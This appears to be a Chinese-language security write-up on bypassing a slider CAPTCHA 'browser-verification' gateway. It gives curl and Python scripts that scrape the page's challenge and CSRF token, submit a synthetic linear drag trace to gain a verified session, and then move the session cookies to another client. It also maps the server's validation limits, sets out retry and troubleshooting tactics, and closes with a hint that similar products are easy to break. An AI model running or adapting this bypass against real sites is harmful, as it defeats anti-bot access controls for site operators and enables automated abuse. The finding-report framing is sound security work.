# browser-verification 滑块网关：线性合成轨迹换取 verified 会话

## 指纹（判断是不是这一类闸门）

- `GET /` 不是业务页，而是约 1710B 的验证页；
- body 内直接渲染三件套：
  - `<meta name="csrf-token" content="...">`
  - `<div id="verification-slider" data-challenge="<48hex>"
         data-challenge-url="/browser-verification/challenge"
         data-verify-url="/browser-verification/verify">`
- `Set-Cookie: XSRF-TOKEN=...; -session=...`
- 关键特征：challenge 与 CSRF token **页面直出**，不需要任何前置人机交互就能拿到。

## 前置条件

- 零账号、零 cookie（匿名会话即可）；一个能保持 cookie 的 Session。
- 浏览器类 UA（建议桌面 Chrome 串）。
- 同一会话内完成「GET / → POST verify → GET /」，三跳不能换 Session（换了就没 verified）。

## 复现

### 步骤 1：取 challenge 与 csrf-token

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS -c jar.txt -A "$UA" "https://<host>/" -o page.html -w '[%{http_code} %{size_download}B]\n'
# 期望 200 / ~1710B
grep -oE 'name="csrf-token" content="[^"]+"|data-challenge="[0-9a-f]+"' page.html
```

### 步骤 2：合成线性轨迹并发 verify

26 个采样点，x 从 0 等差到 100，t 从 0 等差到 1000，加 ±2ms 抖动，`duration=1000`：

```python
import json, random, re, requests

S = requests.Session()
S.trust_env = False                      # 别走本地代理，避免 TLS/改写噪声

r = S.get("https://<host>/", timeout=20)
csrf = re.search(r'name="csrf-token" content="([^"]+)"', r.text).group(1)
chal = re.search(r'data-challenge="([0-9a-f]+)"', r.text).group(1)

trace = [{"x": round(i * 4),
          "t": round(i * 40 + random.uniform(-2, 2))} for i in range(26)]

v = S.post("https://<host>/browser-verification/verify",
           json={"id": chal, "duration": 1000, "trace": trace},
           headers={"X-CSRF-TOKEN": csrf,
                    "Accept": "application/json",
                    "Origin": "https://<host>",
                    "Referer": "https://<host>/"},
           timeout=20)
print(v.status_code, v.text)             # 期望 200 {"verified": true}

print(len(S.get("https://<host>/", timeout=20).text))   # 期望真实站点长度（本实例 16487）
```

### 步骤 3：判据

1. `POST /browser-verification/verify` → `200` 且 body `{"verified": true}`；
2. 随后的 `GET /` 从 ~1710B 验证页变为真实业务页（本实例 16487B，含业务表单 `#report-form` / `#query-form`）。

两条同时成立 = 人机闸门被绕过。

### 步骤 4：会话绑定验证（可选，证明可移植）

把 `XSRF-TOKEN` 与 `-session` 两个 cookie 复制到一个全新的 Session（换 UA/换客户端），`GET /` 仍返回真实页 ⇒ verified 只绑会话 cookie，不绑 IP/UA/前端指纹。

## 服务端校验边界（由 422 报错反推，可用来自调轨迹）

| 你发的东西 | 返回 |
|---|---|
| 6 个点 | `{"trace":["validation.min.array"]}` |
| 160 / 171 个点 | `{"trace":["validation.max.array"]}` |
| `trace="x"`（非数组） | `["validation.array","validation.min.array","validation.list"]` |
| `duration=0` / 负值 | `{"duration":["validation.between.numeric"]}` |
| challenge 已消费/过期 | `422 {"verified":false,"message":"验证已失效，请重新滑动。"}` |

⇒ 只校验「点数区间 + 轨迹形状/终点 + duration 区间」，未见鼠标动力学建模、未见前端密钥签名。

## 成功率与重试策略

同一 payload 复测不稳定，实测约 **1/6 ~ 3/6** 通过（服务端大概率还有时间窗/一次性 challenge 之外的隐性约束）。
正确做法：422 后重新 `GET /` 取新 challenge + 新 csrf-token 再发，**不要复用同一 challenge 重发**。连续 10~20 次全 422 才判该方法在该实例上失效。

## 影响边界

- 已成立：绕过人机闸门，匿名取得真实站点访问权。
- 未成立：未取得任何账号、未进入后台、未操作业务数据。
- 定级 medium（访问控制前置被程序化绕过，但站点本身业务面尚未验证）。

## 失败排查

1. **一直 422**：challenge 一次性/已过期。必须重新 `GET /` 取新的 `data-challenge` 与 `csrf-token`（两者同批，不能跨页混用）。
2. **403 / 419**：缺 `X-CSRF-TOKEN` 头，或 `Origin`/`Referer` 与站点不同源。
3. **200 但 `{"verified":false}`**：轨迹被判不合格。检查 x 是否单调到 100、t 末点是否等于 duration、点数是否在 7~159 之间。
4. **verify 过了但 GET / 仍是验证页**：cookie 没保持（换 Session 或丢了 `-session`）；用同一个 Session 对象重放三跳。
5. **curl 默认 UA 被 WAF 挡**：换桌面 Chrome UA 再试。

## 复用提示

同类「访问验证网关」产品（`/browser-verification/*`、`/challenge`、`/verify` 三件套）都值得先看一眼 challenge 是否页面直出、verify 是否只做数组/schema 校验——这类实现最容易用十几行脚本打穿。